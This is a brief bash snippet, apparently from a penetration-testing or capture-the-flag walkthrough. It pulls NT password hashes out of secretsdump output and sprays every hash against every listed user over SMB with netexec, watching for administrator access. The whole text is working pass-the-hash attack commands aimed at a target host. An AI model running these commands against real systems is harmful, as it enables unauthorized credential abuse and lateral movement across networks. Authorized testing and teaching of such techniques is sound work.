
```bash
:: Extract just the NT hashes from the secretsdump output
cat secretsdump.out | grep ':::' | cut -d: -f4 | sort -u > nthashes.txt

:: Spray every hash across every user — look for [+] and especially (Pwn3d!)
nxc smb $TARGET -u users.txt -H nthashes.txt --continue-on-success
```

